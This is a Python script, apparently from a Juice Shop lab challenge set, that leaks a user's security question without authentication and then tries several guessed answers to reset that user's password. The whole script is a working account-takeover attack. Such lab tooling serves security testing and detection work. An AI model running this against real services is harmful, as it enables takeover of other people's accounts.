#!/usr/bin/env python3
"""
juice_challenge_04_password_reset.py — broken-auth: account takeover via the
security-question password reset.

The reset flow leaks the victim's security question for any email
(GET /rest/user/security-question?email=...) and then lets an attacker set a
new password if they can answer it. This script demonstrates the pattern:
  1. leak the victim's security question (the info-disclosure step), then
  2. attempt a password reset with a candidate answer.

NOTE: whether step 2 actually succeeds depends on the victim's real answer.
The detection pattern is the unauthenticated question-leak + reset attempt.
Run: python3 juice_challenge_04_password_reset.py [--config path/to/juice_config.yaml]
"""
import argparse
import os
import sys

import requests

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import juice_common as jc


def find_config():
    if os.path.exists("juice_config.yaml"):
        return "juice_config.yaml"
    return os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "juice_config.yaml")


def main():
    ap = argparse.ArgumentParser(description="Password reset via security question")
    ap.add_argument("--config", default=find_config())
    args = ap.parse_args()

    cfg = jc.load_config(args.config)
    base = jc.base_url(cfg)
    tout = jc.timeout(cfg)
    # Pick a real known user as the "victim" for the pattern (harmless on a lab).
    victim = jc.known_users(cfg)[0]["email"]
    hdrs = jc.consumer_headers(804)

    print(f"target victim: {victim}")

    # 1. Leak the security question (unauthenticated)
    r = requests.get(f"{base}/rest/user/security-question",
                     params={"email": victim}, headers=hdrs, timeout=tout)
    print(f"question leak: HTTP {r.status_code} body={r.text[:160]}")

    # 2. Attempt a reset with a few candidate answers (pattern, not a reliable exploit)
    candidates = ["lab-answer", "123456", "password", "carls's car is a blue corvette"]
    new_pw = "ResetByLab1!"
    for ans in candidates:
        r = requests.post(f"{base}/rest/user/reset-password",
                          json={"email": victim, "answer": ans,
                                "new": new_pw, "repeat": new_pw},
                          headers=hdrs, timeout=tout)
        print(f"reset attempt (answer={ans!r}) -> HTTP {r.status_code} body={r.text[:120]}")
        if r.status_code == 200:
            print("  [!] reset ACCEPTED — verify the victim can now log in with the new password")
            break

    print("\nDone — password-reset / broken-auth pattern exercised.")


if __name__ == "__main__":
    main()
